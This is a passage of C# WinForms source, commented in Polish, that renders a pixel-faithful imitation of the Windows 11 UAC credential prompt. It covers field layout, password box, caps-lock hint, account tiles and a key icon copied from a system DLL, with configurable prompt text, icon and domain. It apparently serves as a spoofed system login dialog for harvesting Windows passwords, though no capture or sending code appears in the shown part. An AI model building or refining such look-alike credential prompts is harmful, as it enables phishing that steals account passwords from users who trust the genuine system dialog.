
            if (certLinkLbl != null)
            {
                certLinkLbl.Text = CERT_LINK;
                certLinkLbl.Visible = true;
                certLinkLbl.Location = new Point(x, y);
                y += 38;
            }

            if (moreLink != null)
            {
                moreLink.Location = new Point(x, y);
                y += 44;
            }
        }
        else
        {
            if (certLinkLbl != null) certLinkLbl.Visible = false;

            if (detailsLabel != null && detailsShown)
            {
                int dH = 34;
                using (Graphics tmpG = Graphics.FromHwnd(IntPtr.Zero))
                {
                    SizeF dm = tmpG.MeasureString(DETAILS_TEXT ?? "", detailsLabel.Font, availW);
                    dH = Math.Max(22, (int)Math.Ceiling(dm.Height) + 2);
                }
                detailsLabel.Visible = true;
                detailsLabel.Size = new Size(availW, dH);

                if (UI_PRESET == "v2")
                {
                    // W oryginalnym Win11 UAC: Lokalizacja programu jest NAD linkiem "Ukryj szczegóły"
                    detailsLabel.Location = new Point(x, y);
                    y += dH + 14;
                    if (moreLink != null) moreLink.Location = new Point(x, y);
                    y += 50;
                }
                else
                {
                    if (moreLink != null) moreLink.Location = new Point(x, y);
                    y += 28;
                    detailsLabel.Location = new Point(x, y);
                    y += dH + 16;
                }
            }
            else
            {
                if (moreLink != null) moreLink.Location = new Point(x, y);
                if (detailsLabel != null) detailsLabel.Visible = false;
                y += SPC_LINK_TO_PROMPT;
            }
        }

        if (CONSENT_ONLY)
        {
            if (promptLbl != null) promptLbl.Visible = false;
            if (selectedAccountLabel != null) selectedAccountLabel.Visible = false;
            if (userLblRef != null) userLblRef.Visible = false;
            if (userWrapRef != null) userWrapRef.Visible = false;
            if (passLblRef != null) passLblRef.Visible = false;
            if (passWrapRef != null) passWrapRef.Visible = false;
            if (domainLbl != null) domainLbl.Visible = false;
            if (errorLabel != null) errorLabel.Visible = false;
            if (moreOptionsLink != null) moreOptionsLink.Visible = false;
            if (moreOptionsPanel != null) moreOptionsPanel.Visible = false;
            int consentH = y + ((UI_PRESET == "v2") ? 6 : 10);
            contentPanel.ResumeLayout(true);
            return consentH;
        }

        if (promptLbl != null)
        {
            promptLbl.Visible = true;
            int pH = 44;
            using (Graphics tmpG = Graphics.FromHwnd(IntPtr.Zero))
            {
                SizeF pm = tmpG.MeasureString(PROMPT ?? "", promptLbl.Font, availW);
                pH = Math.Max(22, (int)Math.Ceiling(pm.Height) + 4);
            }
            promptLbl.Size = new Size(availW, pH);
            promptLbl.Location = new Point(x, y);
            y += Math.Max(SPC_PROMPT_HEIGHT, pH + 8);
        }

        // ─── Pola logowania zależne od stanu błędu / "Użyj innego konta" ───
        bool showFullFields = (!hasFailedAttempt || useDifferentAccount) && !PASSWORD_ONLY;
        if (showFullFields)
        {
            if (selectedAccountLabel != null) selectedAccountLabel.Visible = false;
            if (userLblRef != null)
            {
                userLblRef.Visible = true;
                userLblRef.Location = new Point(x, y);
                y += SPC_LABEL_TO_FIELD;
            }
            if (userWrapRef != null)
            {
                userWrapRef.Visible = true;
                userWrapRef.Width = availW;
                userWrapRef.Location = new Point(x, y);
                if (fieldUser != null) fieldUser.Width = Math.Max(60, availW - 38);
                if (clearUserBtn != null) clearUserBtn.Location = new Point(availW - 28, 5);
                y += SPC_FIELD_HEIGHT;
            }
        }
        else
        {
            if (userLblRef != null) userLblRef.Visible = false;
            if (userWrapRef != null) userWrapRef.Visible = false;
            if (selectedAccountLabel != null)
            {
                selectedAccountLabel.Text = selectedAccountText;
                selectedAccountLabel.Visible = hasFailedAttempt;
                if (hasFailedAttempt)
                {
                    selectedAccountLabel.Location = new Point(x, y);
                    y += (UI_PRESET == "v2") ? 30 : 26;
                }
            }
        }

        if (passLblRef != null)
        {
            passLblRef.Visible = true;
            passLblRef.Location = new Point(x, y);
            y += SPC_LABEL_TO_FIELD;
        }
        if (passWrapRef != null)
        {
            passWrapRef.Visible = true;
            passWrapRef.Width = availW;
            passWrapRef.Location = new Point(x, y);
            if (fieldPass != null) fieldPass.Width = Math.Max(60, availW - 42);
            if (eyeBtnRef != null) eyeBtnRef.Location = new Point(availW - 30, 5);
        }

        if (hasFailedAttempt)
        {
            if (showFullFields)
            {
                y += (UI_PRESET == "v2") ? 56 : SPC_PASS_TO_DOMAIN;
                if (domainLbl != null)
                {
                    domainLbl.Visible = SHOW_DOMAIN;
                    if (SHOW_DOMAIN)
                    {
                        domainLbl.Location = new Point(x, y);
                        y += Math.Max(26, domainLbl.PreferredHeight + 6);
                    }
                }
            }
            else
            {
                if (domainLbl != null) domainLbl.Visible = false;
                y += (UI_PRESET == "v2") ? 60 : 46;
            }

            if (capsLockLbl != null && capsLockLbl.Visible)
            {
                capsLockLbl.Location = new Point(x, y + 2);
                y += Math.Max(22, capsLockLbl.PreferredHeight + 6);
            }

            if (errorLabel != null)
            {
                errorLabel.MaximumSize = new Size(availW, 0);
                errorLabel.Visible = true;
                errorLabel.Location = new Point(x, y);
                y += Math.Max(18, errorLabel.PreferredHeight + ((UI_PRESET == "v2") ? 32 : 10));
            }

            if (!PASSWORD_ONLY && moreOptionsLink != null)
            {
                moreOptionsLink.Visible = true;
                moreOptionsLink.Location = new Point(x, y);
                y += (UI_PRESET == "v2") ? 28 : 26;

                if (moreOptionsPanel != null)
                {
                    if (moreOptionsExpanded)
                    {
                        moreOptionsPanel.Visible = true;
                        moreOptionsPanel.Location = new Point(x, y);
                        moreOptionsPanel.Size = new Size(availW, 118);
                        if (accountCardBtn != null)
                        {
                            accountCardBtn.Size = new Size(availW, 64);
                            accountCardBtn.Invalidate();
                        }
                        if (differentAccountBtn != null)
                        {
                            differentAccountBtn.Location = new Point(0, 66);
                            differentAccountBtn.Size = new Size(availW, 52);
                            differentAccountBtn.Invalidate();
                        }
                        y += 122;
                    }
                    else
                    {
                        moreOptionsPanel.Visible = false;
                    }
                }
            }
            else
            {
                if (moreOptionsLink != null) moreOptionsLink.Visible = false;
                if (moreOptionsPanel != null) moreOptionsPanel.Visible = false;
            }
        }
        else
        {
            if (errorLabel != null) errorLabel.Visible = false;
            if (moreOptionsLink != null) moreOptionsLink.Visible = false;
            if (moreOptionsPanel != null) moreOptionsPanel.Visible = false;

            y += SPC_PASS_TO_DOMAIN;
            if (domainLbl != null)
            {
                domainLbl.Visible = SHOW_DOMAIN;
                if (SHOW_DOMAIN)
                {
                    domainLbl.Location = new Point(x, y);
                    y += 22;
                }
            }
            if (capsLockLbl != null && capsLockLbl.Visible)
            {
                y += 18;
                capsLockLbl.Location = new Point(x, y);
                y += Math.Max(16, capsLockLbl.PreferredHeight - 2);
            }
        }

        int bottomPad = (capsLockLbl != null && capsLockLbl.Visible && !hasFailedAttempt)
            ? 2
            : ((UI_PRESET == "v2") ? 10 : 14);
        int totalH = y + bottomPad;
        contentPanel.ResumeLayout(true);
        return totalH;
    }

    static void UpdateCapsLockIndicator()
    {
        try
        {
            if (capsLockLbl == null) return;
            NoCapsBalloonTextBox ncb = fieldPass as NoCapsBalloonTextBox;
            if (ncb != null) ncb.HideBalloonNow();
            bool show = !CONSENT_ONLY
                     && fieldPass != null
                     && fieldPass.Focused
                     && Control.IsKeyLocked(Keys.CapsLock);
            if (capsLockLbl.Visible != show)
            {
                capsLockLbl.Visible = show;
                ResizeDialogForState();
            }
        } catch { }
    }

    static string BuildSelectedAccountDisplay(string rawUser)
    {
        string u = (rawUser ?? "").Trim();
        if (string.IsNullOrEmpty(u)) u = Environment.UserName;
        if (string.IsNullOrEmpty(u)) u = "Administrator";
        if (u.Contains("\\") || u.Contains("@")) return u;

        string dom = (DOMAIN ?? "").Trim();
        if (dom.StartsWith("Domena:", StringComparison.OrdinalIgnoreCase)) dom = dom.Substring(7).Trim();
        else if (dom.StartsWith("Domain:", StringComparison.OrdinalIgnoreCase)) dom = dom.Substring(7).Trim();
        if (string.IsNullOrEmpty(dom) || !SHOW_DOMAIN) dom = Environment.MachineName;

        return string.IsNullOrEmpty(dom) ? u : (dom + "\\" + u);
    }

    static void FocusField(TextBox field)
    {
        try
        {
            if (field == null) return;
            field.Focus();
            Panel wrap = field.Parent as Panel;
            if (wrap != null)
            {
                string style = GetStyle(wrap);
                wrap.Tag = "focus:" + style;
                field.BackColor = (style == "box") ? FIELD_BOX_BG_FOCUS : FIELD_BG_FOCUS;
                field.ForeColor = (style == "box") ? FIELD_BOX_TEXT_FOCUS : FIELD_TEXT_FOCUS;
                wrap.Invalidate();
            }
            if (field == fieldUser && clearUserBtn != null)
                clearUserBtn.Visible = (field.Text.Length > 0);
        } catch { }
    }


    // ═══════════════════════════════════════════════════════════════════
    //  7. POLA TEKSTOWE — pomocnicze funkcje
    //     (każde pole to Panel-ramka + TextBox w środku; focus zmienia
    //      kolor ramki przez tag "focus"/"normal" i Paint handler)
    // ═══════════════════════════════════════════════════════════════════

    // Pole tekstowe w dwóch stylach (zgodne z prawdziwym Win11 UAC):
    //  "box"       = pełna zaokrąglona ramka (dla Nazwy użytkownika)
    //  "underline" = tylko dolna linia (dla pola Hasło)
    // Tag Panelu: "normal:box" / "focus:box" / "normal:underline" / "focus:underline"
    static Panel BuildFieldWrap(int x, int y, int w, string style)
    {
        Panel p = new BufferedPanel();
        p.Location = new Point(x, y);
        p.Size = new Size(w, 34);   // 28 → 34 (jak w prawdziwym UAC VM)
        p.BackColor = WHITE_BODY;
        p.Tag = "normal:" + style;
        p.Paint += new PaintEventHandler(PaintFieldBorder);
        return p;
    }

    // Compat overload (zostawiam na wypadek starych wywołań) — domyślnie box
    static Panel BuildFieldWrap(int x, int y, int w)
    {
        return BuildFieldWrap(x, y, w, "box");
    }

    // TextBox wewnątrz zaokrąglonej ramki.
    static TextBox BuildFieldInner(Panel wrap, bool isPassword = false)
    {
        TextBox tb = isPassword ? (TextBox)new NoCapsBalloonTextBox() : new TextBox();
        tb.Font = new Font("Segoe UI", 10);
        tb.BorderStyle = BorderStyle.None;
        tb.Location = new Point(10, 9);           // wycentruj w wyższym panelu
        tb.Size = new Size(wrap.Width - 20, 18);
        tb.BackColor = FIELD_BG_NORMAL;
        tb.ForeColor = FIELD_TEXT_NORMAL;
        wrap.Controls.Add(tb);
        return tb;
    }

    // Dynamiczna ramka + tło gdy pole jest aktywne (ma focus).
    // Zachowuje styl ("box" / "underline") w Tagu.
    static void AttachFocusBorder(TextBox tb, Panel wrap)
    {
        tb.GotFocus  += delegate(object s, EventArgs e)
        {
            try
            {
                string style = GetStyle(wrap);
                wrap.Tag = "focus:" + style;
                tb.BackColor = (style == "box") ? FIELD_BOX_BG_FOCUS : FIELD_BG_FOCUS;
                tb.ForeColor = (style == "box") ? FIELD_BOX_TEXT_FOCUS : FIELD_TEXT_FOCUS;
                wrap.Invalidate();
            } catch { }
        };
        tb.LostFocus += delegate(object s, EventArgs e)
        {
            try
            {
                string style = GetStyle(wrap);
                wrap.Tag = "normal:" + style;
                tb.BackColor = FIELD_BG_NORMAL;
                tb.ForeColor = FIELD_TEXT_NORMAL;
                wrap.Invalidate();
            } catch { }
        };
    }

    // Wyciąga styl ("box"/"underline") z Panel.Tag, domyślnie box.
    static string GetStyle(Panel p)
    {
        try
        {
            string t = (string)p.Tag;
            if (t != null && t.Contains(":"))
            {
                string[] parts = t.Split(':');
                return parts[1];
            }
        } catch { }
        return "box";
    }


    // ═══════════════════════════════════════════════════════════════════
    //  8. RYSOWANIE — Paint handlery (wywoływane przez system przy odświeżaniu)
    // ═══════════════════════════════════════════════════════════════════

    // Ramka pola tekstowego — dwa style:
    //  "box"       = pełna zaokrąglona ramka (Nazwa użytkownika)
    //  "underline" = tylko dolna linia (Hasło) — tak jak w prawdziwym Win11 UAC
    static void PaintFieldBorder(object sender, PaintEventArgs e)
    {
        try
        {
            Panel p = (Panel)sender;
            Graphics g = e.Graphics;
            g.SmoothingMode = SmoothingMode.AntiAlias;

            string tag = (string)p.Tag ?? "normal:box";
            bool focus = tag.StartsWith("focus");
            string style = GetStyle(p);
            Color fill   = focus
                ? ((style == "box") ? FIELD_BOX_BG_FOCUS : FIELD_BG_FOCUS)
                : FIELD_BG_NORMAL;
            Color border = focus ? FIELD_BORDER_FOCUS : FIELD_BORDER_NORMAL;

            if (style == "underline")
            {
                // Subtelnie zaokrąglone tło i obrys + wyraźna dolna linia (jak w prawdziwym Win11 UAC)
                float inset = 0.75f;
                using (GraphicsPath path = RoundRectF(inset, inset, p.Width - 1 - inset * 2, p.Height - 1 - inset * 2, FIELD_RADIUS))
                {
                    using (SolidBrush b = new SolidBrush(fill))
                        g.FillPath(b, path);
                    using (Pen subtlePen = new Pen(DIVIDER, 1f))
                        g.DrawPath(subtlePen, path);
                }
                // Dolna linia: wyraźna szara normalnie (Fluent accent bottom), grubsza niebieska przy focus (2px)
                float penW = focus ? 2f : ((UI_PRESET == "v2") ? 1.75f : 1.5f);
                float yLine = p.Height - (focus ? 1.5f : ((UI_PRESET == "v2") ? 1.5f : 1.25f));
                float xPad = FIELD_RADIUS * 0.55f;
                Color bottomCol = (!focus && UI_PRESET == "v2" && !isDark) ? Color.FromArgb(128, 128, 128) : border;
                using (Pen pen = new Pen(bottomCol, penW))
                    g.DrawLine(pen, xPad, yLine, p.Width - xPad, yLine);
            }
            else
            {
                // BOX: pełna zaokrąglona ramka
                float penW = focus ? 1.5f : 1f;
                float inset = 0.75f;
                using (GraphicsPath path = RoundRectF(inset, inset, p.Width - 1 - inset * 2, p.Height - 1 - inset * 2, FIELD_RADIUS))
                {
                    using (SolidBrush b = new SolidBrush(fill)) g.FillPath(b, path);
                    using (Pen pen = new Pen(border, penW)) g.DrawPath(pen, path);
                }
            }
        }
        catch { /* nie ma crasha — pole po prostu nie narysuje ramki */ }
    }

    // Cienka pozioma linia na górze dolnego paska z przyciskami
    static void PaintBarTopLine(object sender, PaintEventArgs e)
    {
        if (UI_PRESET == "v2" && string.IsNullOrEmpty(CUSTOM_BORDER_HEX)) return;
        Panel p = (Panel)sender;
        e.Graphics.DrawLine(new Pen(DIVIDER, 1), 0, 0, p.Width, 0);
    }

    // Cienka linia na DOLE panelu (pod pasem górnym, oddziela od białego korpusu)
    static void PaintBarBottomLine(object sender, PaintEventArgs e)
    {
        if (UI_PRESET == "v2" && !isDark) return;
        Panel p = (Panel)sender;
        e.Graphics.DrawLine(new Pen(DIVIDER, 1), 0, p.Height - 1, p.Width, p.Height - 1);
    }

    // Cienka ramka dookoła całego okna dialogowego
    static void PaintDialogOutline(object sender, PaintEventArgs e)
    {
        Form f = (Form)sender;
        Graphics g = e.Graphics;
        g.SmoothingMode = SmoothingMode.AntiAlias;
        g.DrawPath(new Pen(DIALOG_EDGE, 1), RoundRect(0, 0, f.Width - 1, f.Height - 1, CORNER));
    }

    // Ikona programu — jeśli ustawione ICON_PATH to wczytaj obrazek,
    // inaczej narysuj domyślną żółtą tarczę z wykrzyknikiem (nieznany wydawca)
    static void PaintProgramIcon(object sender, PaintEventArgs e)
    {
        Graphics g = e.Graphics;
        g.SmoothingMode = SmoothingMode.AntiAlias;
        g.InterpolationMode = InterpolationMode.HighQualityBicubic;
        g.PixelOffsetMode = PixelOffsetMode.HighQuality;

        // Jest własna ikona z pliku? Narysuj ją.
        // JEŚLI NIE MA — nic nie rysujemy (jak prawdziwy UAC dla nieznanego wydawcy).
        Image img = GetIcon();
        if (img != null)
        {
            g.DrawImage(img, 0, 0, ICON_SIZE, ICON_SIZE);
        }
    }

    // Pomocnik hover dla niebieskich linków (podkreślenie + odcień Fluent przy najechaniu)
    static void AttachLinkHover(Label lbl)
    {
        if (lbl == null) return;
        lbl.MouseEnter += delegate(object s, EventArgs e)
        {
            try
            {
                if (UI_PRESET == "v2")
                {
                    lbl.ForeColor = isDark ? Color.FromArgb(180, 242, 255) : Color.FromArgb(0, 62, 146);
                }
            } catch { }
        };
        lbl.MouseLeave += delegate(object s, EventArgs e)
        {
            try
            {
                lbl.ForeColor = LINK;
                lbl.Font = new Font(lbl.Font, FontStyle.Regular);
            } catch { }
        };
    }

    static void SetScrollPos(int newPos)
    {
        try
        {
            int clamped = Math.Max(0, Math.Min(maxScrollPos, newPos));
            scrollPos = clamped;
            if (contentPanel != null) contentPanel.Top = -scrollPos;
            if (thinScrollBar != null && thinScrollBar.Visible) thinScrollBar.Invalidate();
        } catch { }
    }

    static void AttachWheelRecursive(Control root)
    {
        if (root == null) return;
        root.MouseWheel += delegate(object s, MouseEventArgs e)
        {
            if (maxScrollPos > 0) SetScrollPos(scrollPos - e.Delta / 4);
        };
        foreach (Control c in root.Controls)
            AttachWheelRecursive(c);
    }

    static Panel BuildThinScrollBar(Panel parentScrollArea)
    {
        Panel sb = new BufferedPanel();
        sb.Width = 10;
        sb.Height = parentScrollArea.Height;
        sb.Location = new Point(parentScrollArea.Width - 10, 0);
        sb.BackColor = WHITE_BODY;
        sb.Visible = false;
        sb.Cursor = Cursors.Hand;

        sb.Paint += delegate(object s, PaintEventArgs e)
        {
            try
            {
                Control qBand = (contentPanel != null && contentPanel.Controls.Count > 0) ? contentPanel.Controls[0] : null;
                int bandVisH = (qBand != null) ? Math.Max(0, Math.Min(sb.Height, qBand.Bottom - scrollPos)) : 0;
                if (bandVisH > 0)
                {
                    using (SolidBrush bb = new SolidBrush(qBand.BackColor))
                        e.Graphics.FillRectangle(bb, 0, 0, sb.Width, bandVisH);
                }
                if (bandVisH < sb.Height)
                {
                    using (SolidBrush wb = new SolidBrush(WHITE_BODY))
                        e.Graphics.FillRectangle(wb, 0, bandVisH, sb.Width, sb.Height - bandVisH);
                }
                if (maxScrollPos <= 0 || contentPanel == null) return;
                e.Graphics.SmoothingMode = SmoothingMode.AntiAlias;

                int trackTop = 4;
                int trackH = sb.Height - 8;
                if (trackH <= 20) return;
                int totalH = Math.Max(parentScrollArea.Height + 1, contentPanel.Height);
                int thumbH = Math.Max(28, (int)((float)parentScrollArea.Height / totalH * trackH));
                int maxThumbTravel = Math.Max(1, trackH - thumbH);
                int thumbY = trackTop + (int)((float)scrollPos / maxScrollPos * maxThumbTravel);

                bool active = (scrollThumbHover || scrollThumbDrag);
                float wThumb = active ? 6.0f : 2.5f;
                float laneCenter = sb.Width - 5.25f;
                float xThumb = laneCenter - wThumb / 2f;
                Color col = active
                    ? (isDark ? Color.FromArgb(175, 175, 175) : Color.FromArgb(115, 115, 115))
                    : (isDark ? Color.FromArgb(135, 135, 135) : Color.FromArgb(140, 140, 140));

                using (GraphicsPath tp = RoundRectF(xThumb, thumbY, wThumb, thumbH, wThumb / 2f))
                using (SolidBrush br = new SolidBrush(col))
                    e.Graphics.FillPath(br, tp);
            } catch { }
        };
        sb.MouseEnter += delegate(object s, EventArgs e) { scrollThumbHover = true; sb.Invalidate(); };
        sb.MouseLeave += delegate(object s, EventArgs e) { scrollThumbHover = false; sb.Invalidate(); };
        sb.MouseDown += delegate(object s, MouseEventArgs e)
        {
            if (e.Button == MouseButtons.Left && maxScrollPos > 0)
            {
                int trackTop = 4;
                int trackH = Math.Max(20, sb.Height - 8);
                int totalH = Math.Max(parentScrollArea.Height + 1, contentPanel != null ? contentPanel.Height : parentScrollArea.Height + 1);
                int thumbH = Math.Max(28, (int)((float)parentScrollArea.Height / totalH * trackH));
                int maxThumbTravel = Math.Max(1, trackH - thumbH);
                int thumbY = trackTop + (int)((float)scrollPos / maxScrollPos * maxThumbTravel);
                // Kliknięcie poza suwakiem → od razu przeskocz do tego miejsca
                if (e.Y < thumbY || e.Y > thumbY + thumbH)
                {
                    int targetY = Math.Max(0, Math.Min(maxThumbTravel, e.Y - trackTop - thumbH / 2));
                    SetScrollPos((int)((float)targetY / maxThumbTravel * maxScrollPos));
                }
                scrollThumbDrag = true;
                scrollDragStartY = e.Y;
                scrollDragStartPos = scrollPos;
                sb.Invalidate();
            }
        };
        sb.MouseMove += delegate(object s, MouseEventArgs e)
        {
            if (scrollThumbDrag && maxScrollPos > 0)
            {
                int trackH = Math.Max(20, sb.Height - 8);
                int totalH = Math.Max(parentScrollArea.Height + 1, contentPanel != null ? contentPanel.Height : parentScrollArea.Height + 1);
                int thumbH = Math.Max(28, (int)((float)parentScrollArea.Height / totalH * trackH));
                int maxThumbTravel = Math.Max(1, trackH - thumbH);
                int dy = e.Y - scrollDragStartY;
                SetScrollPos(scrollDragStartPos + (int)((float)dy / maxThumbTravel * maxScrollPos));
            }
        };
        sb.MouseUp += delegate(object s, MouseEventArgs e) { scrollThumbDrag = false; sb.Invalidate(); };

        parentScrollArea.Controls.Add(sb);
        return sb;
    }

    // Krzyżyk (×) do czyszczenia pola "Nazwa użytkownika" (podświetla się na niebiesko przy hover + subtelny kafelek)
    static void PaintClearCross(Graphics g, Rectangle rect, bool hover, bool down)
    {
        try
        {
            g.SmoothingMode = SmoothingMode.AntiAlias;
            bool whiteFocusedBox = (!isDark || UI_PRESET == "v2");
            if (UI_PRESET == "v2" && (hover || down))
            {
                Color pill = whiteFocusedBox
                    ? (down ? Color.FromArgb(228, 228, 228) : Color.FromArgb(240, 240, 240))
                    : (down ? Color.FromArgb(72, 72, 72) : Color.FromArgb(60, 60, 60));
                using (GraphicsPath hp = RoundRectF(0.5f, 0.5f, rect.Width - 1f, rect.Height - 1f, 3.5f))
                using (SolidBrush hb = new SolidBrush(pill))
                    g.FillPath(hb, hp);
            }
            Color col = (hover || down)
                ? (whiteFocusedBox ? Color.FromArgb(0, 103, 192) : LINK)
                : (whiteFocusedBox ? Color.FromArgb(100, 100, 100) : Color.FromArgb(185, 185, 185));
            float cx = rect.Width / 2f;
            float cy = rect.Height / 2f;
            float d  = 4.0f;
            using (Pen p = new Pen(col, 1.25f))
            {
                p.StartCap = LineCap.Round;
                p.EndCap   = LineCap.Round;
                g.DrawLine(p, cx - d, cy - d, cx + d, cy + d);
                g.DrawLine(p, cx + d, cy - d, cx - d, cy + d);
            }
        }
        catch { }
    }

    // Ikona oka w polu hasła (oryginalny styl Win11: subtelny kafelek przy hover + powieka/źrenica)
    static void PaintEyeIcon(Graphics g, Rectangle rect, bool hover, bool down)
    {
        try
        {
            g.SmoothingMode = SmoothingMode.AntiAlias;
            if (UI_PRESET == "v2" && (hover || down))
            {
                Color pill = isDark
                    ? (down ? Color.FromArgb(72, 72, 72) : Color.FromArgb(58, 58, 58))
                    : (down ? Color.FromArgb(228, 228, 228) : Color.FromArgb(241, 241, 241));
                using (GraphicsPath hp = RoundRectF(0.5f, 0.5f, rect.Width - 1f, rect.Height - 1f, 3.5f))
                using (SolidBrush hb = new SolidBrush(pill))
                    g.FillPath(hb, hp);
            }
            Color col = (hover || down)
                ? LINK
                : (isDark ? Color.FromArgb(185, 185, 185) : Color.FromArgb(95, 95, 95));
            float cx = rect.Width / 2f;
            float cy = rect.Height / 2f;
            using (Pen p = new Pen(col, 1.2f))
            using (GraphicsPath lid = new GraphicsPath())
            {
                p.StartCap = LineCap.Round;
                p.EndCap   = LineCap.Round;
                lid.AddBezier(cx - 6.2f, cy + 1.4f, cx - 2.8f, cy - 4.4f, cx + 2.8f, cy - 4.4f, cx + 6.2f, cy + 1.4f);
                g.DrawPath(p, lid);
                g.DrawEllipse(p, cx - 2.0f, cy - 1.0f, 4.0f, 4.0f);
            }
        }
        catch { }
    }

    static GraphicsPath cachedCredKeyPath = null;
    static GraphicsPath GetCredProvsKeyPath()
    {
        if (cachedCredKeyPath != null) return cachedCredKeyPath;
        // Dokładny wektor SVG #13516 z C:\Windows\System32\credprovs.dll (viewBox 0 0 2048 2048)
        const string d =
            "M2048 1573v475h-512v-256h-256v-256h-256v-207q-74 39-155 59t-165 20q-97 0-187-25t-168-71-142-110-111-143-71-168T0 704q0-97 25-187t71-168 110-142T349 96t168-71T704 0q97 0 187 25t168 71 142 110 111 143 71 168 25 187q0 51-8 101t-23 98l671 670zm-128 54l-690-690q22-57 36-114t14-119q0-119-45-224t-124-183-183-123-224-46q-119 0-224 45T297 297 174 480t-46 224q0 119 45 224t124 183 183 123 224 46q97 0 190-33t169-95h89v256h256v256h256v256h256v-293zM512 384q27 0 50 10t40 27 28 41 10 50q0 27-10 50t-27 40-41 28-50 10q-27 0-50-10t-40-27-28-41-10-50q0-27 10-50t27-40 41-28 50-10z";
        GraphicsPath gp = new GraphicsPath(FillMode.Alternate);
        try
        {
            System.Collections.Generic.List<string> toks = new System.Collections.Generic.List<string>();
            int idx = 0;
            while (idx < d.Length)
            {
                char ch = d[idx];
                if (ch == ' ' || ch == ',' || ch == '\t' || ch == '\r' || ch == '\n') { idx++; continue; }
                if (char.IsLetter(ch)) { toks.Add(ch.ToString()); idx++; continue; }
                int start = idx;
                if (ch == '-' || ch == '+') idx++;
                while (idx < d.Length && (char.IsDigit(d[idx]) || d[idx] == '.')) idx++;
                if (idx > start) toks.Add(d.Substring(start, idx - start));
                else idx++;
            }

            float cx = 0f, cy = 0f, sx = 0f, sy = 0f, lastQx = 0f, lastQy = 0f;
            char cmd = ' ', prevCmd = ' ';
            int ti = 0;
            Func<float> nextNum = delegate()
            {
                float v = 0f;
                if (ti < toks.Count)
                    float.TryParse(toks[ti++], System.Globalization.NumberStyles.Float, System.Globalization.CultureInfo.InvariantCulture, out v);
                return v;
            };
            Action<float, float, float, float> addQuad = delegate(float qx, float qy, float ex, float ey)
            {
                float c1x = cx + (2f / 3f) * (qx - cx);
                float c1y = cy + (2f / 3f) * (qy - cy);
                float c2x = ex + (2f / 3f) * (qx - ex);
                float c2y = ey + (2f / 3f) * (qy - ey);
                gp.AddBezier(cx, cy, c1x, c1y, c2x, c2y, ex, ey);
                lastQx = qx; lastQy = qy;
                cx = ex; cy = ey;
            };

            while (ti < toks.Count)
            {
                if (toks[ti].Length == 1 && char.IsLetter(toks[ti][0]))
                    cmd = toks[ti++][0];
                else if (cmd == 'M') cmd = 'L';
                else if (cmd == 'm') cmd = 'l';

                switch (cmd)
                {
                    case 'M':
                        gp.StartFigure();
                        cx = nextNum(); cy = nextNum(); sx = cx; sy = cy; break;
                    case 'm':
                        gp.StartFigure();
                        cx += nextNum(); cy += nextNum(); sx = cx; sy = cy; break;
                    case 'L':
                        { float nx = nextNum(), ny = nextNum(); gp.AddLine(cx, cy, nx, ny); cx = nx; cy = ny; break; }
                    case 'l':
                        { float nx = cx + nextNum(), ny = cy + nextNum(); gp.AddLine(cx, cy, nx, ny); cx = nx; cy = ny; break; }
                    case 'H':
                        { float nx = nextNum(); gp.AddLine(cx, cy, nx, cy); cx = nx; break; }
                    case 'h':
                        { float nx = cx + nextNum(); gp.AddLine(cx, cy, nx, cy); cx = nx; break; }
                    case 'V':
                        { float ny = nextNum(); gp.AddLine(cx, cy, cx, ny); cy = ny; break; }
                    case 'v':
                        { float ny = cy + nextNum(); gp.AddLine(cx, cy, cx, ny); cy = ny; break; }
                    case 'Q':
                        { float qx = nextNum(), qy = nextNum(), ex = nextNum(), ey = nextNum(); addQuad(qx, qy, ex, ey); break; }
                    case 'q':
                        { float qx = cx + nextNum(), qy = cy + nextNum(), ex = cx + nextNum(), ey = cy + nextNum(); addQuad(qx, qy, ex, ey); break; }
                    case 'T':
                        {
                            float qx = (prevCmd == 'Q' || prevCmd == 'q' || prevCmd == 'T' || prevCmd == 't') ? (2f * cx - lastQx) : cx;
                            float qy = (prevCmd == 'Q' || prevCmd == 'q' || prevCmd == 'T' || prevCmd == 't') ? (2f * cy - lastQy) : cy;
                            float ex = nextNum(), ey = nextNum();
                            addQuad(qx, qy, ex, ey);
                            break;
                        }
                    case 't':
                        {
                            float qx = (prevCmd == 'Q' || prevCmd == 'q' || prevCmd == 'T' || prevCmd == 't') ? (2f * cx - lastQx) : cx;
                            float qy = (prevCmd == 'Q' || prevCmd == 'q' || prevCmd == 'T' || prevCmd == 't') ? (2f * cy - lastQy) : cy;
                            float ex = cx + nextNum(), ey = cy + nextNum();
                            addQuad(qx, qy, ex, ey);
                            break;
                        }
                    case 'Z':
                    case 'z':
                        gp.CloseFigure();
                        cx = sx; cy = sy; break;
                }
                prevCmd = cmd;
            }
        }
        catch { }
        cachedCredKeyPath = gp;
        return cachedCredKeyPath;
    }

    // Kafelek konta na liście po kliknięciu "Więcej opcji" (klucz z credprovs.dll #13516 / ludzik dla "Użyj innego konta")
    static void PaintAccountRow(Graphics g, Rectangle rect, string label, bool selected, bool hover, bool isKeyIcon)
    {
        try
        {
            g.SmoothingMode = SmoothingMode.AntiAlias;
            g.Clear(WHITE_BODY);

            Color bg;
            if (selected)
                bg = isDark
                    ? (hover ? Color.FromArgb(68, 68, 68) : Color.FromArgb(56, 56, 56))
                    : (hover ? Color.FromArgb(242, 242, 242) : Color.FromArgb(249, 249, 249));
            else
                bg = hover
                    ? (isDark ? Color.FromArgb(50, 50, 50) : Color.FromArgb(245, 245, 245))
                    : WHITE_BODY;

            using (GraphicsPath rowPath = RoundRectF(0.5f, 0.5f, rect.Width - 1f, rect.Height - 1f, 2f))
            using (SolidBrush br = new SolidBrush(bg))
                g.FillPath(br, rowPath);

            float keySize = 30f;
            float keyX = 30f;
            float keyY = (rect.Height - keySize) / 2f;

            if (isKeyIcon)
            {
                Color keyCol = isDark ? Color.FromArgb(240, 240, 240) : Color.FromArgb(16, 16, 16);
                GraphicsState st = g.Save();
                try
                {
                    g.TranslateTransform(keyX, keyY);
                    float sc = keySize / 2048f;
                    g.ScaleTransform(sc, sc);
                    using (SolidBrush kb = new SolidBrush(keyCol))
                        g.FillPath(kb, GetCredProvsKeyPath());
                }
                finally { g.Restore(st); }
            }
            else
            {
                // Jasnoszare kółko + pełna sylwetka użytkownika — dokładnie jak w Win11 UAC "Użyj innego konta"
                float avS = 28f;
                float avX = keyX + (keySize - avS) / 2f;
                float avY = (rect.Height - avS) / 2f;
                float icx = avX + avS / 2f;
                float icy = avY + avS / 2f;
                Color circleBg = isDark ? Color.FromArgb(74, 74, 74) : Color.FromArgb(240, 240, 240);
                Color userFg   = isDark ? Color.FromArgb(200, 200, 200) : Color.FromArgb(136, 136, 136);
